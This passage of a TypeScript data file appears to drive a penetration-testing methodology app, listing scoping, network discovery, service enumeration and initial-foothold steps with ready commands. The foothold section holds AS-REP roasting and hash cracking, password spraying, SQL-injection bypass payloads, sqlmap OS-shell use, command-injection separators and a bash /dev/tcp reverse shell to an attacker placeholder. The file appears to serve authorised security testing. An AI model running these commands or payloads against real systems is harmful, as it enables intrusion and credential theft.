import { MethodologyPhase } from '@/types/methodology';

export const METHODOLOGY_PHASES: MethodologyPhase[] = [
  // ==========================================================================
  // PHASE 00: PREPARATION
  // ==========================================================================
  {
    id: 'phase-00-prep',
    number: 0,
    numberStr: '00',
    title: 'Preparation',
    shortTitle: 'Preparation',
    description: 'Engagement scoping, network range validation, tool setup, note initialization, and credential database provisioning.',
    iconName: 'ClipboardList',
    categories: [
      {
        id: 'prep-scope',
        phaseId: 'phase-00-prep',
        title: 'Scope & Rules of Engagement',
        description: 'Verify in-scope assets, out-of-scope exclusion lists, testing windows, and client emergency contact protocols.',
        items: [
          {
            id: 'prep-scope-verification',
            phaseId: 'phase-00-prep',
            categoryId: 'prep-scope',
            title: 'Verify Scope Boundaries',
            purpose: 'Ensure testing activities strictly adhere to agreed IP ranges, domains, and exclusions to prevent unauthorized system disruption.',
            priority: 'high',
            prerequisites: ['Written authorization and Rules of Engagement (RoE) document'],
            tools: ['Scope Document', 'Client Contact Matrix'],
            commands: [
              {
                title: 'Record In-Scope Target IP Range',
                command: 'echo "{{TARGET}}" >> in_scope_targets.txt',
                description: 'Save authorized targets to project tracking file.',
              },
            ],
            whatToLookFor: [
              'Explicit CIDR ranges and domain names',
              'Excluded critical production infrastructure (OT, domain root DCs, medical devices)',
              'Permitted test times and emergency stop contacts',
            ],
            nextSteps: [
              {
                title: 'Validate IP Ranges & Network Routing',
                targetItemId: 'prep-ip-ranges',
                reason: 'Verify route reachability after scope confirmation',
              },
            ],
          },
          {
            id: 'prep-ip-ranges',
            phaseId: 'phase-00-prep',
            categoryId: 'prep-scope',
            title: 'IP Ranges & Network Routing',
            purpose: 'Validate connectivity to assigned target ranges through VPN or local interface.',
            priority: 'high',
            prerequisites: ['Active VPN connection or direct local segment access'],
            tools: ['ip', 'ping', 'traceroute'],
            commands: [
              {
                title: 'Check Route to Target Segment',
                command: 'ip route get {{TARGET}}',
                description: 'Confirm default gateway or dedicated VPN tunnel interface routes to target.',
              },
              {
                title: 'Single Probe Ping',
                command: 'ping -c 2 -W 1 {{TARGET}}',
                description: 'ICMP echo check (note: ICMP may be filtered by firewalls).',
              },
            ],
            whatToLookFor: [
              'Correct tun0 or eth0 interface routing',
              'Subnet mask and broadcast boundaries',
            ],
            nextSteps: [
              {
                title: 'Initialize Credential Database',
                targetItemId: 'prep-cred-db',
                reason: 'Prepare database for storing recovered hashes and tokens',
              },
            ],
          },
        ],
      },
      {
        id: 'prep-loot-setup',
        phaseId: 'phase-00-prep',
        title: 'Notes & Credential Database',
        description: 'Prepare structured directory hierarchy for logs, scan outputs, screenshots, and credentials.',
        items: [
          {
            id: 'prep-cred-db',
            phaseId: 'phase-00-prep',
            categoryId: 'prep-loot-setup',
            title: 'Credential Database & Storage',
            purpose: 'Establish secure local storage for discovered usernames, plaintext passwords, hashes, Kerberos tickets, and private keys.',
            priority: 'medium',
            prerequisites: ['Local workstation readiness'],
            tools: ['KeepassXC', 'SQLite', 'NetExec DB'],
            commands: [
              {
                title: 'Initialize NetExec Workspace',
                command: 'nxc smb --init-db',
                description: 'Initialize or verify local NetExec SQLite backend.',
              },
            ],
            whatToLookFor: [
              'Encrypted storage for high-value client credentials',
              'Consistent credential normalization (DOMAIN\\Username vs Username@domain)',
            ],
            nextSteps: [
              {
                title: 'Begin Host Discovery',
                targetItemId: 'host-disc-tcp',
                reason: 'Proceed to network discovery once workspace is initialized',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 01: HOST DISCOVERY
  // ==========================================================================
  {
    id: 'phase-01-host-discovery',
    number: 1,
    numberStr: '01',
    title: 'Host Discovery',
    shortTitle: 'Host Discovery',
    description: 'Identify live systems, active IP addresses, open TCP/UDP transport ports, OS signatures, and preliminary service fingerprints.',
    iconName: 'Radar',
    categories: [
      {
        id: 'host-disc-tcp',
        phaseId: 'phase-01-host-discovery',
        title: 'TCP Scanning',
        description: 'Fast SYN sweeps, top 1000 ports, and full 65535 TCP port sweeps.',
        items: [
          {
            id: 'host-disc-syn-sweep',
            phaseId: 'phase-01-host-discovery',
            categoryId: 'host-disc-tcp',
            title: 'TCP SYN Ping / Sweep',
            purpose: 'Quickly identify responsive hosts in target subnet without completing full 3-way handshakes.',
            priority: 'high',
            prerequisites: ['Network layer access'],
            tools: ['nmap', 'masscan', 'arp-scan'],
            commands: [
              {
                title: 'Nmap Fast SYN Discovery',
                command: 'sudo nmap -sn -PS21,22,80,443,445,3389 {{TARGET}} -oN hosts_alive.txt',
                description: 'Discover live hosts using common port SYN probes without port scanning.',
              },
              {
                title: 'Nmap Top 1000 TCP Scan',
                command: 'sudo nmap -sS -sV -T4 --open -oN initial_tcp_{{TARGET}}.txt {{TARGET}}',
                description: 'Scan top 1000 ports with version detection and default timing.',
              },
            ],
            whatToLookFor: [
              'Responsive host IPs',
              'Filtered vs Closed ports (firewall presence)',
              'Common core ports: 22 (SSH), 80/443 (Web), 445 (SMB), 3389 (RDP)',
            ],
            possibleFindings: [
              { id: 'f-host-alive', title: 'Live Host Confirmed', type: 'host-alive' },
            ],
            nextSteps: [
              {
                title: 'Full 65535 TCP Port Sweep',
                targetItemId: 'host-disc-all-tcp',
                reason: 'Uncover non-standard high ports and administration consoles',
              },
              {
                title: 'Service & Version Enumeration',
                targetItemId: 'host-disc-service-enum',
                reason: 'Fingerprint exact service software banners',
              },
            ],
          },
          {
            id: 'host-disc-all-tcp',
            phaseId: 'phase-01-host-discovery',
            categoryId: 'host-disc-tcp',
            title: 'Full TCP Range (1-65535)',
            purpose: 'Detect hidden services, developer consoles, and backup ports hosted on non-standard high ports.',
            priority: 'medium',
            prerequisites: ['Host confirmed live'],
            tools: ['nmap', 'rustscan'],
            commands: [
              {
                title: 'Nmap Full Port Range',
                command: 'sudo nmap -p- -sS --min-rate 1000 -T4 -oN all_ports_{{TARGET}}.txt {{TARGET}}',
                description: 'Fast full port scan to ensure no obscure services are missed.',
              },
            ],
            whatToLookFor: [
              'High HTTP ports (8000, 8080, 8443, 8888, 9000)',
              'Internal DB / cache ports (6379, 9200, 27017, 5000)',
            ],
            nextSteps: [
              {
                title: 'UDP Service Sweep',
                targetItemId: 'host-disc-udp',
                reason: 'Check for UDP services like SNMP, DNS, TFTP',
              },
            ],
          },
        ],
      },
      {
        id: 'host-disc-udp',
        phaseId: 'phase-01-host-discovery',
        title: 'UDP Scanning',
        description: 'Probe common UDP services that frequently bypass perimeter defenses or leak sensitive configuration.',
        items: [
          {
            id: 'host-disc-udp-top',
            phaseId: 'phase-01-host-discovery',
            categoryId: 'host-disc-udp',
            title: 'Top UDP Services Sweep',
            purpose: 'Discover critical UDP daemons such as SNMP (161), DNS (53), TFTP (69), NTP/Time (123), and IPMI (623).',
            priority: 'medium',
            prerequisites: ['Host confirmed live'],
            tools: ['nmap', 'onesixtyone'],
            commands: [
              {
                title: 'Nmap Top UDP Scan',
                command: 'sudo nmap -sU --top-ports 50 --open -sV -oN udp_top_{{TARGET}}.txt {{TARGET}}',
                description: 'Scan top 50 high-impact UDP ports.',
              },
            ],
            whatToLookFor: [
              'UDP 161 (SNMP community string extraction)',
              'UDP 123 (W32Time Timeroasting vulnerability)',
              'UDP 623 (IPMI cipher 0 or hash extraction)',
            ],
            possibleFindings: [
              { id: 'f-udp-snmp', title: 'SNMP Port 161 Detected', type: 'snmp-detected' },
              { id: 'f-udp-ntp', title: 'NTP/Time Port 123 Detected', type: 'ntp-detected' },
            ],
            nextSteps: [
              {
                title: 'OS & Service Fingerprinting',
                targetItemId: 'host-disc-os-detection',
                reason: 'Determine OS kernel and TCP stack details',
              },
            ],
          },
        ],
      },
      {
        id: 'host-disc-fingerprint',
        phaseId: 'phase-01-host-discovery',
        title: 'OS Detection & Service Fingerprinting',
        description: 'Determine remote operating system family (Windows vs Linux) and detailed software banner information.',
        items: [
          {
            id: 'host-disc-os-detection',
            phaseId: 'phase-01-host-discovery',
            categoryId: 'host-disc-fingerprint',
            title: 'OS Detection & TCP Fingerprint',
            purpose: 'Ascertain whether the target runs Windows (Desktop / Server) or Linux distribution via TTL analysis and Nmap OS fingerprints.',
            priority: 'high',
            prerequisites: ['Open TCP/UDP ports detected'],
            tools: ['nmap'],
            commands: [
              {
                title: 'Nmap OS Detection & Safe Scripts',
                command: 'sudo nmap -O -sC -sV -p 22,80,135,139,445,3389 {{TARGET}} -oN os_detect_{{TARGET}}.txt',
                description: 'Perform active OS detection and safe NSE service scripts.',
              },
            ],
            whatToLookFor: [
              'TTL ~128 (Windows) vs TTL ~64 (Linux/UNIX)',
              'Specific Windows Server builds (e.g. 2016, 2019, 2022)',
              'Linux distribution (Ubuntu, Debian, RHEL, CentOS)',
            ],
            nextSteps: [
              {
                title: 'Proceed to Per-Host Enumeration',
                targetItemId: 'perhost-smb-enum',
                reason: 'Transition to deep service-specific discovery',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 02: PER-HOST ENUMERATION
  // ==========================================================================
  {
    id: 'phase-02-per-host',
    number: 2,
    numberStr: '02',
    title: 'Per-Host Enumeration',
    shortTitle: 'Per-Host Enum',
    description: 'Deep protocol-specific enumeration across DNS, SMB, RPC, LDAP, HTTP/HTTPS, WinRM, MSSQL, and secondary network services.',
    iconName: 'Server',
    categories: [
      {
        id: 'perhost-smb',
        phaseId: 'phase-02-per-host',
        title: 'SMB (Port 139 / 445)',
        description: 'Null sessions, anonymous share listing, SMB signing policy, and OS version interrogation.',
        items: [
          {
            id: 'perhost-smb-enum',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-smb',
            title: 'SMB Null Session & Share Enumeration',
            purpose: 'Query SMB service for unauthenticated share access, guest permissions, password policies, and OS build information.',
            priority: 'high',
            prerequisites: ['Port 445 or 139 open'],
            conditions: {
              requiresPorts: [445, 139],
              requiresServices: ['smb', 'microsoft-ds', 'netbios-ssn'],
            },
            relationships: [
              { type: 'reveals', findingType: 'writable-smb-share', description: 'Discovers writable or readable shares' },
              { type: 'enables', targetItemId: 'foothold-anon-access', description: 'Enables anonymous file downloads' },
            ],
            tools: ['netexec', 'smbclient', 'smbmap', 'rpcclient'],
            commands: [
              {
                title: 'NetExec SMB Null Session & Share Check',
                command: "nxc smb {{TARGET}} -u '' -p '' --shares",
                description: 'Test anonymous credentials and list share access permissions.',
              },
              {
                title: 'NetExec Guest Session Share Check',
                command: "nxc smb {{TARGET}} -u 'guest' -p '' --shares",
                description: 'Test guest credentials which often have read access to non-default shares.',
              },
              {
                title: 'smbclient Interactive Anonymous Connection',
                command: "smbclient -N -L //{{TARGET}}/",
                description: 'List all public shares anonymously via smbclient.',
              },
              {
                title: 'Check SMB Signing Policy',
                command: "nxc smb {{TARGET}} --gen-relay-list smb_signing_disabled.txt",
                description: 'Verify if SMB signing is disabled or not required (enables NTLM relay attacks).',
              },
            ],
            whatToLookFor: [
              'READ or WRITE permissions on non-default shares (e.g., Development, Public, Backups, IT, HR)',
              'SMB Signing: False (critical NTLM relay vector)',
              'Windows OS version, domain name, and computer NetBIOS name',
            ],
            possibleFindings: [
              { id: 'f-smb-available', title: 'SMB Service Available', type: 'smb-available' },
              { id: 'f-smb-writable', title: 'Writable SMB Share Discovered', type: 'writable-smb-share' },
              { id: 'f-smb-signing-off', title: 'SMB Signing Not Required', type: 'smb-signing-disabled' },
            ],
            nextSteps: [
              {
                title: 'Download & Hunt Secrets in SMB Shares',
                targetItemId: 'cred-attack-hunting',
                reason: 'Inspect accessible files for passwords and scripts',
              },
              {
                title: 'RPC Anonymous User Enumeration',
                targetItemId: 'perhost-rpc-enum',
                reason: 'Extract domain users and groups via MSRPC',
              },
            ],
          },
        ],
      },
      {
        id: 'perhost-rpc',
        phaseId: 'phase-02-per-host',
        title: 'RPC (Port 135 / High RPC)',
        description: 'MSRPC endpoint mapper queries, null session user queries, and RID cycling.',
        items: [
          {
            id: 'perhost-rpc-enum',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-rpc',
            title: 'MSRPC Null Session & RID Cycling',
            purpose: 'Query SAMR and LSA RPC interfaces without credentials to extract valid usernames, group memberships, and domain SIDs.',
            priority: 'high',
            prerequisites: ['Port 135 or 445 open'],
            conditions: {
              requiresPorts: [135, 445],
            },
            tools: ['rpcclient', 'netexec', 'impacket-rpcdump'],
            commands: [
              {
                title: 'NetExec RID Cycling (Anonymous)',
                command: "nxc smb {{TARGET}} -u '' -p '' --rid-brute 500-2000",
                description: 'Brute-force Relative Identifiers (RIDs) to enumerate domain or local user accounts.',
              },
              {
                title: 'rpcclient Null Session Query',
                command: "rpcclient -U '' -N {{TARGET}} -c 'enumdomusers; enumdomgroups; querydominfo'",
                description: 'Connect via rpcclient to dump domain users, groups, and domain info.',
              },
            ],
            whatToLookFor: [
              'List of active domain or local user accounts',
              'Disabled vs Active accounts',
              'Domain SID for silver/golden ticket forging or BloodHound analysis',
            ],
            possibleFindings: [
              { id: 'f-users-discovered', title: 'Valid Usernames Discovered', type: 'users-discovered' },
            ],
            nextSteps: [
              {
                title: 'AS-REP Roasting on Discovered Users',
                targetItemId: 'foothold-asrep-roast',
                reason: 'Check discovered users for Kerberos pre-auth disabled',
              },
            ],
          },
        ],
      },
      {
        id: 'perhost-ldap',
        phaseId: 'phase-02-per-host',
        title: 'LDAP (Port 389 / 636)',
        description: 'Lightweight Directory Access Protocol anonymous bind, base naming contexts, and schema inspection.',
        items: [
          {
            id: 'perhost-ldap-enum',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-ldap',
            title: 'LDAP RootDSE & Anonymous Bind',
            purpose: 'Extract domain naming context, domain controllers, supported SASL mechanisms, and anonymous directory data.',
            priority: 'high',
            prerequisites: ['Port 389 or 636 open'],
            conditions: {
              requiresPorts: [389, 636, 3268],
            },
            tools: ['ldapsearch', 'windapsearch', 'netexec'],
            commands: [
              {
                title: 'Dump LDAP RootDSE Naming Contexts',
                command: "ldapsearch -x -H ldap://{{TARGET}} -s base namingContexts",
                description: 'Extract the root domain DN (e.g. DC=corp,DC=local).',
              },
              {
                title: 'Test Anonymous LDAP Bind',
                command: "nxc ldap {{TARGET}} -u '' -p ''",
                description: 'Verify if LDAP allows anonymous directory browsing.',
              },
            ],
            whatToLookFor: [
              'Fully Qualified Domain Name (FQDN) from namingContexts',
              'Forest functional level and domain controller computer names',
            ],
            possibleFindings: [
              { id: 'f-ad-detected', title: 'Active Directory Domain Detected', type: 'ad-detected' },
            ],
            nextSteps: [
              {
                title: 'Full AD Enumeration',
                targetItemId: 'ad-enum-users',
                reason: 'Perform comprehensive AD queries once domain credentials are secured',
              },
            ],
          },
        ],
      },
      {
        id: 'perhost-web',
        phaseId: 'phase-02-per-host',
        title: 'HTTP / HTTPS (Port 80, 443, 8080)',
        description: 'Web application discovery, virtual host routing, robots.txt, tech stack fingerprinting, and API endpoints.',
        items: [
          {
            id: 'perhost-http-tech',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-web',
            title: 'Web Tech Stack & Content Discovery',
            purpose: 'Identify web server engines, frameworks (PHP, ASP.NET, Spring, Django), hidden directories, admin panels, and APIs.',
            priority: 'high',
            prerequisites: ['HTTP (80/8080) or HTTPS (443/8443) open'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443],
            },
            tools: ['whatweb', 'ffuf', 'feroxbuster', 'curl'],
            commands: [
              {
                title: 'WhatWeb Technology Fingerprint',
                command: 'whatweb -a 3 http://{{TARGET}}',
                description: 'Fingerprint CMS, server headers, cookies, and underlying framework versions.',
              },
              {
                title: 'Directory & File Fuzzing with ffuf',
                command: 'ffuf -u http://{{TARGET}}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,204,301,302,307,401,403 -fc 404',
                description: 'Discover administration portals, backup archives, configuration files, and API routes.',
              },
              {
                title: 'Virtual Host (VHost) Fuzzing',
                command: "ffuf -u http://{{TARGET}} -H 'Host: FUZZ.{{DOMAIN|corp.local}}' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 0",
                description: 'Identify hidden virtual hosts routed through same web server IP.',
              },
            ],
            whatToLookFor: [
              'Login portals, admin dashboards (e.g. /admin, /wp-admin, /manager/html)',
              'API documentation (/swagger, /api/v1, /graphql)',
              'Exposed git repositories (/.git/HEAD) or environment files (/.env)',
            ],
            possibleFindings: [
              { id: 'f-web-admin', title: 'Admin Login Portal Discovered', type: 'web-admin-portal' },
            ],
            nextSteps: [
              {
                title: 'Test Default Web Credentials',
                targetItemId: 'foothold-default-creds',
                reason: 'Try vendor default passwords on discovered portals',
              },
            ],
          },
        ],
      },
      {
        id: 'perhost-winrm-mssql',
        phaseId: 'phase-02-per-host',
        title: 'WinRM & MSSQL Services',
        description: 'Evaluate management and database protocols for direct remote command execution or authentication.',
        items: [
          {
            id: 'perhost-winrm-check',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-winrm-mssql',
            title: 'WinRM Remote Management Check (5985/5986)',
            purpose: 'Check if PowerShell Remoting / Windows Remote Management endpoint is active and listening for credentials.',
            priority: 'high',
            prerequisites: ['Port 5985 or 5986 open'],
            conditions: {
              requiresPorts: [5985, 5986],
            },
            tools: ['netexec', 'evil-winrm'],
            commands: [
              {
                title: 'NetExec WinRM Protocol Banner Check',
                command: 'nxc winrm {{TARGET}}',
                description: 'Interrogate WinRM service for Windows OS and computer name.',
              },
            ],
            whatToLookFor: [
              'WinRM service responsive (allows instant interactive shell once credentials are obtained)',
            ],
            nextSteps: [
              {
                title: 'Validate Credentials via WinRM',
                targetItemId: 'cred-mgmt-winrm',
                reason: 'Obtain PowerShell shell immediately if credentials are known',
              },
            ],
          },
          {
            id: 'perhost-mssql-check',
            phaseId: 'phase-02-per-host',
            categoryId: 'perhost-winrm-mssql',
            title: 'MSSQL Instance Enumeration (Port 1433)',
            purpose: 'Query Microsoft SQL Server for instance names, authentication modes (SQL auth vs Windows integrated), and default accounts.',
            priority: 'high',
            prerequisites: ['Port 1433 open'],
            conditions: {
              requiresPorts: [1433],
            },
            tools: ['netexec', 'impacket-mssqlclient'],
            commands: [
              {
                title: 'NetExec MSSQL Instance Check',
                command: 'nxc mssql {{TARGET}}',
                description: 'Query MSSQL browser and instance metadata.',
              },
            ],
            whatToLookFor: [
              'SQL Server version (2012, 2016, 2019, 2022)',
              'Named instances or non-default ports',
            ],
            nextSteps: [
              {
                title: 'Validate Credentials against MSSQL',
                targetItemId: 'cred-mgmt-mssql',
                reason: 'Execute queries and enable xp_cmdshell if credentials work',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 03: INITIAL FOOTHOLD
  // ==========================================================================
  {
    id: 'phase-03-foothold',
    number: 3,
    numberStr: '03',
    title: 'Initial Foothold',
    shortTitle: 'Initial Foothold',
    description: 'Exploit unauthenticated vulnerabilities, default credentials, password sprays, AS-REP roasting, or web flaws to obtain first shell or account.',
    iconName: 'Flame',
    categories: [
      {
        id: 'foothold-auth-bypass',
        phaseId: 'phase-03-foothold',
        title: 'Anonymous Access & Default Credentials',
        description: 'Leverage factory defaults, anonymous file access, or unauthenticated services.',
        items: [
          {
            id: 'foothold-anon-access',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-auth-bypass',
            title: 'Exploit Anonymous Access',
            purpose: 'Download files from unprotected SMB shares, FTP roots, or NFS exports to recover cleartext credentials or private keys.',
            priority: 'high',
            prerequisites: ['Anonymous read permission confirmed on SMB, FTP, or NFS'],
            conditions: {
              requiresAnyFindings: ['writable-smb-share', 'smb-available', 'ftp-anon'],
            },
            tools: ['smbclient', 'wget', 'showmount'],
            commands: [
              {
                title: 'Recursively Mirror SMB Share',
                command: "smbclient //{{TARGET}}/Public -N -c 'prompt OFF; recurse ON; mget *'",
                description: 'Download all accessible documents and scripts for offline secrets hunting.',
              },
            ],
            whatToLookFor: [
              '.config, .kdbx, .pfx, id_rsa, web.config, unattend.xml, password backup spreadsheets',
            ],
            nextSteps: [
              {
                title: 'Hunt Credentials in Recovered Files',
                targetItemId: 'cred-attack-hunting',
                reason: 'Analyze downloaded data for valid login secrets',
              },
            ],
          },
          {
            id: 'foothold-default-creds',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-auth-bypass',
            title: 'Test Default & Vendor Credentials',
            purpose: 'Test known vendor defaults on administrative services (Tomcat manager:admin, Jenkins, Grafana admin:admin, MSSQL sa:sa).',
            priority: 'high',
            prerequisites: ['Admin portal or database service discovered'],
            tools: ['hydra', 'netexec', 'curl'],
            commands: [
              {
                title: 'Tomcat Default Credential Check',
                command: "curl -s -u admin:admin http://{{TARGET}}:8080/manager/html | grep -i 'Tomcat Web Application Manager'",
                description: 'Test default Tomcat manager credentials for WAR deployment RCE.',
              },
              {
                title: 'MSSQL SA Default Password Test',
                command: "nxc mssql {{TARGET}} -u 'sa' -p 'sa' -p 'Password123!' -p ''",
                description: 'Test SA account with common factory passwords.',
              },
            ],
            whatToLookFor: [
              'HTTP 200 OK on authenticated endpoints',
              'Pwn3d! status indicator in NetExec',
            ],
            possibleFindings: [
              { id: 'f-valid-cred', title: 'Valid Credential Discovered', type: 'valid-credential' },
            ],
            nextSteps: [
              {
                title: 'Validate Credentials Across Network',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Determine scope of access with newly discovered credential',
              },
            ],
          },
        ],
      },
      {
        id: 'foothold-pre-auth',
        phaseId: 'phase-03-foothold',
        title: 'AS-REP Roasting (Zero Credentials Required)',
        description: 'Extract crackable Kerberos password hashes for accounts configured without Kerberos pre-authentication.',
        items: [
          {
            id: 'foothold-asrep-roast',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-pre-auth',
            title: 'AS-REP Roasting on Discovered Usernames',
            purpose: 'Request encrypted AS-REP responses for domain user accounts with DONT_REQ_PREAUTH set, crackable offline with Hashcat.',
            priority: 'high',
            prerequisites: ['Kerberos port 88 active', 'Target domain name known', 'Candidate username list available'],
            conditions: {
              requiresPorts: [88],
            },
            tools: ['impacket-GetNPUsers', 'netexec'],
            commands: [
              {
                title: 'AS-REP Roast with impacket-GetNPUsers',
                command: "impacket-GetNPUsers '{{DOMAIN|corp.local}}/' -usersfile users.txt -format hashcat -outputfile asrep.hashes -dc-ip {{TARGET}} -no-pass",
                description: 'Query domain controller for AS-REP hashes for all candidate usernames without authenticating.',
              },
              {
                title: 'NetExec AS-REP Roast',
                command: "nxc ldap {{TARGET}} -u users.txt -p '' --asreproast asrep_nxc.txt",
                description: 'Run AS-REP roast check across user list using NetExec.',
              },
              {
                title: 'Crack Recovered AS-REP Hashes',
                command: "hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt -o cracked_asrep.txt",
                description: 'Crack Kerberos 5 AS-REP etype 23 hashes offline.',
              },
            ],
            whatToLookFor: [
              '$krb5asrep$23$ hash strings successfully saved to output file',
              'Cracked plaintext passwords in cracked_asrep.txt',
            ],
            possibleFindings: [
              { id: 'f-asrep-hash', title: 'AS-REP Hash Recovered', type: 'asrep-hash' },
              { id: 'f-valid-domain-cred', title: 'Valid Domain User Discovered', type: 'valid-domain-cred' },
            ],
            nextSteps: [
              {
                title: 'Validate Domain Credentials',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Validate cracked user credentials across SMB, LDAP, WinRM',
              },
            ],
          },
        ],
      },
      {
        id: 'foothold-pass-spray',
        phaseId: 'phase-03-foothold',
        title: 'Password Spraying',
        description: 'Test single, seasonal passwords against all discovered domain user accounts without triggering account lockouts.',
        items: [
          {
            id: 'foothold-spraying',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-pass-spray',
            title: 'Targeted Password Spraying',
            purpose: 'Spray 1 or 2 high-probability passwords (e.g., Spring2024!, Welcome123!) across all discovered user accounts.',
            priority: 'medium',
            prerequisites: ['User account list', 'Domain password lockout policy verified'],
            tools: ['netexec', 'kerbrute'],
            commands: [
              {
                title: 'Inspect Password Lockout Policy First',
                command: "nxc smb {{TARGET}} -u '' -p '' --pass-pol",
                description: 'Confirm Account Lockout Threshold before spraying to avoid locking enterprise accounts.',
              },
              {
                title: 'Spray Single Password via NetExec',
                command: "nxc smb {{TARGET}} -u users.txt -p 'Spring2024!' --continue-on-success",
                description: 'Spray single password against SMB service across all usernames.',
              },
            ],
            whatToLookFor: [
              '[+] STATUS_SUCCESS / Pwn3d! indicators',
              'Accounts requiring password change on next logon',
            ],
            nextSteps: [
              {
                title: 'Credential Management & Validation',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Test successful credentials across all administrative interfaces',
              },
            ],
          },
        ],
      },
      {
        id: 'foothold-web-injection',
        phaseId: 'phase-03-foothold',
        title: 'Web Injection to Shell (SQLi / Command Injection)',
        description: 'Abuse unsanitised input in SQL queries and OS calls to bypass auth, dump credentials, or execute commands on the web host.',
        items: [
          {
            id: 'foothold-web-sqli',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-injection',
            title: 'SQL Injection: Auth Bypass, Dump & RCE',
            purpose: 'Confirm injectable parameters, bypass login forms, extract credential tables, and (on supported stacks) pivot to OS command execution.',
            priority: 'high',
            prerequisites: ['Web application with form fields, URL parameters, or JSON bodies reachable'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            relationships: [
              { type: 'requires', targetItemId: 'perhost-http-tech', description: 'Needs mapped endpoints and parameters first' },
              { type: 'reveals', findingType: 'valid-credential', description: 'Dumped password/hash tables often yield reusable creds' },
            ],
            tools: ['sqlmap', 'curl', 'burpsuite', 'ghauri'],
            commands: [
              {
                title: 'Manual Boolean / Error Probe',
                command: "curl -s \"http://{{TARGET}}/item?id=1'\" ; curl -s \"http://{{TARGET}}/item?id=1'--+-\"",
                description: "A broken response on a lone quote and a normal one on '-- - strongly suggests injection.",
              },
              {
                title: 'Login Form Auth Bypass Payloads',
                command: "# username field:  ' OR 1=1-- -   |   admin'-- -   |   ') OR ('1'='1",
                description: 'Classic tautology payloads to bypass authentication on vulnerable login forms.',
              },
              {
                title: 'sqlmap Automated Enumeration',
                command: "sqlmap -u 'http://{{TARGET}}/item?id=1' --batch --dbs --threads=4",
                description: 'Fingerprint the DBMS and list databases; add --tables --dump to extract user/credential tables.',
              },
              {
                title: 'sqlmap to OS Shell (stacked queries / xp_cmdshell / INTO OUTFILE)',
                command: "sqlmap -u 'http://{{TARGET}}/item?id=1' --batch --os-shell",
                description: 'Attempt direct OS command execution where the DBMS and privileges allow (MSSQL xp_cmdshell, MySQL FILE priv, PostgreSQL).',
              },
            ],
            whatToLookFor: [
              'SQL errors, differing content length on true/false conditions, or time delays on SLEEP() payloads',
              'Dumped users/passwords/hashes tables → feed to the Loot Locker and crack offline',
              'FILE/write privileges (MySQL INTO OUTFILE, MSSQL xp_cmdshell) enabling webshell drop or RCE',
            ],
            possibleFindings: [
              { id: 'f-sqli-vuln', title: 'SQL Injection Confirmed', type: 'sqli-vuln' },
              { id: 'f-sqli-creds', title: 'Credentials Dumped via SQLi', type: 'valid-credential' },
              { id: 'f-web-rce', title: 'Web RCE / OS Shell Achieved', type: 'web-rce' },
            ],
            nextSteps: [
              {
                title: 'Hunt & Validate Dumped Credentials',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Reuse dumped DB credentials against SMB, SSH, WinRM, and other portals',
              },
              {
                title: 'Triage the New Shell',
                targetPhaseId: 'phase-07-win-foothold',
                reason: 'Stabilise the shell and enumerate the host once OS execution is achieved',
              },
            ],
          },
          {
            id: 'foothold-web-cmdi',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-injection',
            title: 'OS Command Injection',
            purpose: 'Inject shell metacharacters into parameters passed to system calls (ping, DNS lookup, file conversion, export features) to run arbitrary commands.',
            priority: 'high',
            prerequisites: ['Feature that likely shells out (network tools, file processing, export/convert, admin utilities)'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['curl', 'burpsuite', 'commix'],
            commands: [
              {
                title: 'Injection Separators to Try',
                command: "# ;id   |   | id   |   || id   |   & id   |   `id`   |   $(id)   |   %0aid (newline)",
                description: 'Append these to a parameter value; a successful uid=/gid= in the response confirms execution.',
              },
              {
                title: 'Blind OOB / Time-Based Confirmation',
                command: "curl -s \"http://{{TARGET}}/ping?host=127.0.0.1%3B%20sleep%205\"",
                description: 'If the response is delayed ~5s, command execution is blind but present. Swap sleep for a curl/nslookup to your box for OOB proof.',
              },
              {
                title: 'commix Automated Exploitation',
                command: "commix --url='http://{{TARGET}}/ping?host=127.0.0.1' -p host --os-cmd='id'",
                description: 'Automatically detect and exploit command injection, then drop to an interactive pseudo-shell.',
              },
              {
                title: 'Spawn Reverse Shell',
                command: "# payload:  ;bash -c 'bash -i >& /dev/tcp/{{ATTACKER_IP}}/443 0>&1'   (URL-encode before sending)",
                description: 'Catch with nc -lvnp 443 on your attacking host once execution is confirmed.',
              },
            ],
            whatToLookFor: [
              'Command output (uid=, directory listings) reflected in the HTTP response',
              'Timing delays or OOB DNS/HTTP callbacks for blind injection',
              'The service account context (www-data, apache, IIS APPPOOL) you land as',
            ],
            possibleFindings: [
              { id: 'f-cmdi-vuln', title: 'Command Injection Confirmed', type: 'cmd-injection' },
              { id: 'f-cmdi-rce', title: 'Web RCE / Reverse Shell', type: 'web-rce' },
              { id: 'f-cmdi-shell', title: 'Interactive Shell Established', type: 'shell-obtained' },
            ],
            nextSteps: [
              {
                title: 'Triage the Foothold Shell',
                targetPhaseId: 'phase-07-win-foothold',
                reason: 'Stabilise shell, check privileges, and begin local enumeration',
              },
              {
                title: 'Hunt Credentials on the Host',
                targetItemId: 'cred-attack-hunting',
                reason: 'Search config files and history for reusable secrets',
